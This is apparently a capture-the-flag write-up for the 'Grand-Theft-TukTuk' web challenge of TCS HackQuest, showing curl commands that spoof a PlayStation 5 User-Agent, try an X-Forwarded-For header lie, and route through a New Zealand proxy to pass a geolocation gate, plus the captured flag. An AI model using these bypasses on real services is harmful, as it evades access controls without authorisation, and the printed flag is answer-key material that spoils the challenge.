# GRAND-THEFT-TUKTUK — TCS HackQuest (200 pts)

> The wait is finally over. Grand Theft TukTuk VI is here. After 13 years of development, several delays, and a concerning amount of money spent on tuk-tuk physics, we're finally ready.
>
> Also, our fans demanded that we release the game first and exclusively on "The Console Which Plays It Best." We respect our fans. Occasionally.
>
> The release hits one of the place where the clock strikes midnight first. The rest of the world can continue being patient. They've had plenty of practice.

**Flag:** `HQ11{1111aef77a9ea1a592c14687d04f434d}`

The flag rotates, so the value above is the capture from 06:00 UTC that the dashboard accepted. See the note at the bottom for getting a fresh one.

---

## First look

The site answers with a themed **403 Forbidden** page. Big "403", "Wasted", "Access Denied", and a footer that doesn't quite match the rest:

> The Console which plays it Best

Two hints in one line. The game is console-exclusive, and the page is telling us which console it thinks we are on.

The source of the page has CSS classes for three footer states: `console`, `location`, and `play`, plus a style for `.wasted span.flag`. That is a state machine: prove the console, prove the location, then the release date lets you play and the flag gets rendered.

## Stage 1 — be the right console

The footer changes when the request carries a PlayStation 5 user agent:

```bash
curl -s -A 'Mozilla/5.0 (PlayStation 5)' http://challenge.tcshackquest.com:37714/ \
  | grep -o '<footer[^>]*>.*</footer>' | sed 's/<[^>]*>//g'

# Console Configured
```

Still a 403, but the page now tells us the console check passed. The server only needs the string `PlayStation 5` in the UA; the full browser UA works too.

![Console check and the NZ bypass](screenshots/01-nz-trick.png)

## Stage 2 — be in the right place

The page is still 403 because the release is region-locked. This is the "release hits one of the place where the clock strikes midnight first" part, and it's the classic New Zealand early-release trick.

First I tried the usual header lie: `X-Forwarded-For` with a Kiribati address (103.73.80.5, the country whose Line Islands see midnight first). The page didn't move:

```bash
curl -s -o /dev/null -w '%{http_code}\n' -A 'Mozilla/5.0 (PlayStation 5)' \
  -H 'X-Forwarded-For: 103.73.80.5' http://challenge.tcshackquest.com:37714/
# 403
```

So the location check is tied to the real connection, not a header I can rewrite. The fix is to actually answer from the region. I routed the request through a New Zealand exit and repeated it:

```bash
curl -s --proxy-insecure -x https://<nz-exit>:443 \
  http://ip-api.com/json/ | jq -r .country
# New Zealand

curl -s --proxy-insecure -x https://<nz-exit>:443 \
  -A 'Mozilla/5.0 (PlayStation 5)' \
  http://challenge.tcshackquest.com:37714/ | grep -o 'HQ11{[^}]*}'
# HQ11{...}
```

This time the server returned **200 OK**, the title changed to **Access Granted**, the page said **RESPECT++**, and the flag was inside the `<span class="flag">` the CSS had been hinting at.

![Access Granted with the flag](screenshots/02-access-granted.png)

## Why it works

There are two independent gates and neither one is enforced where the player can see it:

1. The console check is a substring match on the User-Agent. Any client can claim to be a PS5.
2. The location check is node-side geolocation of the connection. It ignored `X-Forwarded-For`, so the only way through is to originate the request from a place where the release is live.

The release-status page is also the game page. When both gates pass, the same template renders the flag instead of the 403, which is why the CSS already contained a style for it.

The flag itself rotates (the value changed between captures minutes apart), so a value captured once may not match later. The confirmed capture is at the top of this writeup.

## Quick reference

```bash
# 1) console gate
curl -s -A 'Mozilla/5.0 (PlayStation 5)' http://challenge.tcshackquest.com:37714/

# 2) region gate: route through a New Zealand exit (or any "midnight first" region)
curl -s --proxy-insecure -x https://<nz-exit>:443 \
  -A 'Mozilla/5.0 (PlayStation 5)' \
  http://challenge.tcshackquest.com:37714/ | grep -o 'HQ11{[^}]*}'
```

Evidence kept in `evidence/`: the 403 page after the console check (`403-console-configured.html`), the 200 response with the flag (`access-granted.html`), and the response headers.

Flag: `HQ11{1111aef77a9ea1a592c14687d04f434d}`
